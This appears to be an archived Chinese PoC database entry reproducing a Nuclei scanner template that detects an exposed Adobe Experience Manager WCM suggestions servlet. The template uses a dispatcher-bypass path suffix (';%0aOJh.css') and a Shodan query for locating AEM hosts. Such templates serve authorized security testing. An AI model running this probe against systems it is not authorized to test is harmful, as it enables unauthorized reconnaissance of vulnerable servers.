---
title: 'aem-wcm-suggestions-servlet: AEM WCM Suggestions Servlet'
cve: ''
severity: 低危
type: ''
vendor: ''
product: AEM WCM Suggestions Servlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-wcm-suggestions-servlet.yaml
biupoc_url: https://poc.biu.life/ti/ElEsfZSUfU2s_QlmRImY5y0EdgorJcONxIYnYfx0Ux2k767MwpxLW-sy2aJBpNV02dVu2kMVBqmi_iRTBE_KvNHpXA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-wcm-suggestions-servlet.yaml
- https://s4e.io/tools/aem-wcm-suggestions-servlet-scanner
---

# aem-wcm-suggestions-servlet: AEM WCM Suggestions Servlet

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ElEsfZSUfU2s_QlmRImY5y0EdgorJcONxIYnYfx0Ux2k767MwpxLW-sy2aJBpNV02dVu2kMVBqmi_iRTBE_KvNHpXA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：AEM WCM Suggestions Servlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AEM WCM Suggestions Servlet is exposed.

## PoC

```yaml
id: aem-wcm-suggestions-servlet

info:
  name: AEM WCM Suggestions Servlet
  author: DhiyaneshDk
  severity: low
  description: AEM WCM Suggestions Servlet is exposed.
  reference:
    - https://speakerdeck.com/0ang3el/hunting-for-security-bugs-in-aem-webapps?slide=96
  metadata:
    max-request: 1
    shodan-query: http.component:"Adobe Experience Manager"
  tags: aem,misconfig,intrusive,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/bin/wcm/contentfinder/connector/suggestions.json;%0aOJh.css?query_term=path%3a/&pre={{randstr}}'

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - '{{randstr}}'
          - '"results":'
          - '"suggestions":'
        condition: and
# digest: 4b0a0048304602210083f3ac894b37fd62c9afe8761324b257938be6a2e03fb18117813653c0b1c5a2022100d0ba9203295e051c9609f26b425a76835a6ae8679ff5f04f2d19141f3b07b1fc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-wcm-suggestions-servlet-aem-wcm-suggestions-servlet.yaml`](../../pocs/2025/2025_aem-wcm-suggestions-servlet-aem-wcm-suggestions-servlet.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-wcm-suggestions-servlet.yaml
- https://s4e.io/tools/aem-wcm-suggestions-servlet-scanner
